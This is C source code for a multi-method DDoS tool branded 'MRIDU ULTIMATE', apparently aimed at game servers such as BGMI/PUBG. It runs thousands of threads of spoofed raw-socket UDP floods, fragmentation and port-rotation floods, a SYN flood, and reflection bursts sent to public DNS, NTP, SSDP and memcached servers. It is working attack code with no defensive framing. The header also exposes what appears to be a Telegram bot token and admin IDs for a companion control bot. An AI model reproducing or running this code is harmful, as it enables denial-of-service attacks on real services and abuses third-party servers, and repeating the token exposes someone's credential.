#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <fcntl.h>
#include <signal.h>
#include <netdb.h>

// ============================================
// OWNER: @appealable
// BOT CONFIGURATION (for Mridu.py)
// ============================================
// BOT_TOKEN = "8795625111:AAEoL3-i185zJS9sIFstfQIDs_42GcjkOik"
// ADMIN_IDS = ["6772525821"]
// OWNER = "@appealable"
// ============================================

#define THREADS 10000
#define MAX_PKT 65507
#define BURST 2000
#define SOCKETS 50
#define AMP_FACTOR 20

static int running = 1;
static unsigned int rnd;

// Game payloads (BGMI/PUBG style)
unsigned char game1[] = {
    0x13,0x00,0x00,0x00,0x01,0x00,0x00,0x00,
    0x02,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00
};

unsigned char game2[] = {
    0x02,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
};

unsigned char game3[] = {
    0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
};

// Amplification payloads
unsigned char dns[] = {
    0x12,0x34,0x01,0x00,0x00,0x01,0x00,0x00,
    0x00,0x00,0x00,0x00,0x03,0x77,0x77,0x77,
    0x06,0x67,0x6f,0x6f,0x67,0x6c,0x65,0x03,
    0x63,0x6f,0x6d,0x00,0x00,0x01,0x00,0x01
};

unsigned char ntp[] = {
    0x17,0x00,0x03,0x2a,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
};

unsigned char ssdp[] = {
    0x4d,0x2d,0x53,0x45,0x41,0x52,0x43,0x48,
    0x20,0x2a,0x20,0x48,0x54,0x54,0x50,0x2f,
    0x31,0x2e,0x31,0x0d,0x0a,0x48,0x4f,0x53,
    0x54,0x3a,0x20,0x32,0x33,0x39,0x2e,0x32,
    0x35,0x35,0x2e,0x32,0x35,0x35,0x2e,0x32,
    0x35,0x30,0x3a,0x31,0x39,0x30,0x30,0x0d,
    0x0a,0x4d,0x41,0x4e,0x3a,0x20,0x22,0x73,
    0x73,0x64,0x70,0x3a,0x64,0x69,0x73,0x63,
    0x6f,0x76,0x65,0x72,0x22,0x0d,0x0a,0x4d,
    0x58,0x3a,0x20,0x33,0x0d,0x0a,0x53,0x54,
    0x3a,0x20,0x73,0x73,0x64,0x70,0x3a,0x61,
    0x6c,0x6c,0x0d,0x0a,0x0d,0x0a
};

unsigned char memcached[] = {
    0x00,0x00,0x00,0x00,0x00,0x01,0x00,0x00,
    0x73,0x74,0x61,0x74,0x73,0x0d,0x0a,0x0a
};

struct attack_data {
    struct sockaddr_in addr;
    int port;
    int time;
};

unsigned int fast_rand() {
    rnd = rnd * 1103515245 + 12345;
    return rnd;
}

unsigned short chksum(unsigned short *b, int n) {
    unsigned long s = 0;
    while (n--) s += *b++;
    s = (s >> 16) + (s & 0xffff);
    s += (s >> 16);
    return (unsigned short)(~s);
}

void random_payload(unsigned char *buf, int sz) {
    for (int i = 0; i < sz; i++) buf[i] = fast_rand() % 256;
    memcpy(buf, "MRIDU-HARD", 10);
}

void *udp_flood(void *arg) {
    struct attack_data *d = (struct attack_data*)arg;
    char buf[MAX_PKT];
    struct iphdr *ip = (struct iphdr*)buf;
    struct udphdr *udp = (struct udphdr*)(buf + sizeof(struct iphdr));
    
    int socks[SOCKETS], cnt = 0;
    for (int i = 0; i < SOCKETS; i++) {
        socks[i] = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if (socks[i] < 0) socks[i] = socket(AF_INET, SOCK_DGRAM, 0);
        if (socks[i] >= 0) {
            int x = 1;
            setsockopt(socks[i], IPPROTO_IP, IP_HDRINCL, &x, sizeof(x));
            int b = 1024 * 1024 * 100;
            setsockopt(socks[i], SOL_SOCKET, SO_SNDBUF, &b, sizeof(b));
            fcntl(socks[i], F_SETFL, O_NONBLOCK);
            cnt++;
        }
    }
    if (!cnt) return NULL;
    
    memset(buf, 0, sizeof(buf));
    ip->ihl = 5; ip->version = 4; ip->tos = 0;
    ip->tot_len = sizeof(struct iphdr) + sizeof(struct udphdr) + 1400;
    ip->id = htons(fast_rand() % 65535);
    ip->frag_off = 0; ip->ttl = 255;
    ip->protocol = IPPROTO_UDP; ip->check = 0;
    ip->saddr = fast_rand();
    ip->daddr = d->addr.sin_addr.s_addr;
    
    udp->source = htons(fast_rand() % 65535);
    udp->dest = htons(d->port);
    udp->len = htons(sizeof(struct udphdr) + 1400);
    udp->check = 0;
    
    unsigned char *pl = (unsigned char*)(udp + 1);
    int m = fast_rand() % 7;
    if (m == 0) memcpy(pl, game1, sizeof(game1));
    else if (m == 1) memcpy(pl, game2, sizeof(game2));
    else if (m == 2) memcpy(pl, game3, sizeof(game3));
    else if (m == 3) memcpy(pl, dns, sizeof(dns));
    else if (m == 4) memcpy(pl, ntp, sizeof(ntp));
    else if (m == 5) memcpy(pl, ssdp, sizeof(ssdp));
    else memcpy(pl, memcached, sizeof(memcached));
    
    for (int i = 0; i < 1400; i++) if (pl[i] == 0) pl[i] = fast_rand() % 256;
    ip->check = chksum((unsigned short*)buf, ip->tot_len >> 1);
    
    time_t end = time(NULL) + d->time;
    while (running && time(NULL) < end) {
        for (int b = 0; b < BURST; b++) {
            for (int s = 0; s < cnt; s++) {
                sendto(socks[s], buf, ip->tot_len, 0, (struct sockaddr*)&d->addr, sizeof(d->addr));
            }
        }
        ip->saddr = fast_rand();
        udp->source = htons(fast_rand() % 65535);
        ip->id = htons(fast_rand() % 65535);
        ip->check = chksum((unsigned short*)buf, ip->tot_len >> 1);
        usleep(5);
    }
    for (int i = 0; i < cnt; i++) close(socks[i]);
    return NULL;
}

void *udp_frag(void *arg) {
    struct attack_data *d = (struct attack_data*)arg;
    int socks[10];
    for (int i = 0; i < 10; i++) {
        socks[i] = socket(AF_INET, SOCK_DGRAM, 0);
        int b = 1024 * 1024 * 100;
        setsockopt(socks[i], SOL_SOCKET, SO_SNDBUF, &b, sizeof(b));
    }
    
    unsigned char *data = malloc(65507);
    for (int i = 0; i < 65507; i++) data[i] = fast_rand() % 256;
    
    time_t end = time(NULL) + d->time;
    while (running && time(NULL) < end) {
        for (int s = 0; s < 10; s++) {
            int off = 0;
            while (off < 65507) {
                int sz = (65507 - off < 1400) ? (65507 - off) : 1400;
                sendto(socks[s], data + off, sz, 0, (struct sockaddr*)&d->addr, sizeof(d->addr));
                off += sz;
            }
        }
        usleep(10);
    }
    free(data);
    for (int i = 0; i < 10; i++) close(socks[i]);
    return NULL;
}

void *udp_port_rotate(void *arg) {
    struct attack_data *d = (struct attack_data*)arg;
    unsigned char *payload = malloc(65000);
    random_payload(payload, 65000);
    
    time_t end = time(NULL) + d->time;
    while (running && time(NULL) < end) {
        int sock = socket(AF_INET, SOCK_DGRAM, 0);
        int b = 1024 * 1024 * 100;
        setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &b, sizeof(b));
        
        int src = 1024 + (fast_rand() % 64511);
        struct sockaddr_in src_addr;
        src_addr.sin_family = AF_INET;
        src_addr.sin_port = htons(src);
        src_addr.sin_addr.s_addr = INADDR_ANY;
        bind(sock, (struct sockaddr*)&src_addr, sizeof(src_addr));
        
        for (int i = 0; i < 10000; i++) {
            sendto(sock, payload, 65000, 0, (struct sockaddr*)&d->addr, sizeof(d->addr));
        }
        close(sock);
    }
    free(payload);
    return NULL;
}

void *udp_amp(void *arg) {
    struct attack_data *d = (struct attack_data*)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    int b = 1024 * 1024 * 100;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &b, sizeof(b));
    
    char *amps[] = {
        "8.8.8.8", "8.8.4.4", "1.1.1.1", "9.9.9.9",
        "208.67.222.222", "208.67.220.220", "8.26.56.26",
        "156.154.70.1", "156.154.71.1", "8.20.247.20"
    };
    
    time_t end = time(NULL) + d->time;
    while (running && time(NULL) < end) {
        for (int i = 0; i < 10; i++) {
            struct sockaddr_in amp;
            amp.sin_family = AF_INET;
            inet_pton(AF_INET, amps[i], &amp.sin_addr);
            for (int j = 0; j < AMP_FACTOR; j++) {
                if (i < 4) {
                    amp.sin_port = htons(53);
                    sendto(sock, dns, sizeof(dns), 0, (struct sockaddr*)&amp, sizeof(amp));
                } else if (i < 6) {
                    amp.sin_port = htons(123);
                    sendto(sock, ntp, sizeof(ntp), 0, (struct sockaddr*)&amp, sizeof(amp));
                } else if (i < 8) {
                    amp.sin_port = htons(1900);
                    sendto(sock, ssdp, sizeof(ssdp), 0, (struct sockaddr*)&amp, sizeof(amp));
                } else {
                    amp.sin_port = htons(11211);
                    sendto(sock, memcached, sizeof(memcached), 0, (struct sockaddr*)&amp, sizeof(amp));
                }
            }
        }
        usleep(10);
    }
    close(sock);
    return NULL;
}

void *syn_flood(void *arg) {
    struct attack_data *d = (struct attack_data*)arg;
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (sock < 0) return NULL;
    
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    
    char buf[4096];
    struct iphdr *ip = (struct iphdr*)buf;
    struct tcphdr *tcp = (struct tcphdr*)(buf + sizeof(struct iphdr));
    
    time_t end = time(NULL) + d->time;
    while (running && time(NULL) < end) {
        ip->ihl = 5; ip->version = 4; ip->tos = 0;
        ip->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr));
        ip->id = htons(fast_rand() % 65535);
        ip->frag_off = 0; ip->ttl = 255;
        ip->protocol = IPPROTO_TCP; ip->check = 0;
        ip->saddr = fast_rand();
        ip->daddr = d->addr.sin_addr.s_addr;
        
        tcp->source = htons(fast_rand() % 65535);
        tcp->dest = htons(d->port);
        tcp->seq = fast_rand();
        tcp->doff = 5;
        tcp->syn = 1;
        tcp->window = htons(65535);
        tcp->check = 0;
        
        ip->check = chksum((unsigned short*)buf, ip->tot_len >> 1);
        sendto(sock, buf, ntohs(ip->tot_len), 0, (struct sockaddr*)&d->addr, sizeof(d->addr));
    }
    close(sock);
    return NULL;
}

int main(int c, char **v) {
    if (c < 4) {
        printf("./Mridu IP PORT TIME\n");
        printf("Example: ./Mridu 1.2.3.4 8080 60\n");
        printf("\n========================================\n");
        printf("   OWNER: @mridupawa\n");
        printf("========================================\n");
        return 1;
    }
    
    rnd = time(NULL);
    struct attack_data d;
    d.port = atoi(v[2]);
    d.time = atoi(v[3]);
    d.addr.sin_family = AF_INET;
    d.addr.sin_port = htons(d.port);
    d.addr.sin_addr.s_addr = inet_addr(v[1]);
    
    printf("\n========================================\n");
    printf("   MRIDU ULTIMATE - HARD MODE\n");
    printf("========================================\n");
    printf(" Owner: @mridupawa\n");
    printf(" Target: %s:%d\n", v[1], d.port);
    printf(" Time: %d seconds\n", d.time);
    printf(" Threads: %d\n", THREADS);
    printf(" Methods: UDP Flood + Frag + PortRotate + Amp + SYN\n");
    printf("========================================\n\n");
    
    pthread_t t[THREADS];
    for (int i = 0; i < THREADS; i++) {
        int m = i % 5;
        if (m == 0) pthread_create(&t[i], NULL, udp_flood, &d);
        else if (m == 1) pthread_create(&t[i], NULL, udp_frag, &d);
        else if (m == 2) pthread_create(&t[i], NULL, udp_port_rotate, &d);
        else if (m == 3) pthread_create(&t[i], NULL, udp_amp, &d);
        else pthread_create(&t[i], NULL, syn_flood, &d);
    }
    
    printf("[+] Attack Running...\n");
    printf("[+] Owner: @mridupawa\n");
    sleep(d.time);
    running = 0;
    for (int i = 0; i < THREADS; i++) {
        // pthread_cancel(t[i]);
        pthread_join(t[i], NULL);
    }
    
    printf("\n[+] Attack Complete!\n");
    printf("[+] Owner: @mridupawa\n");
    return 0;
}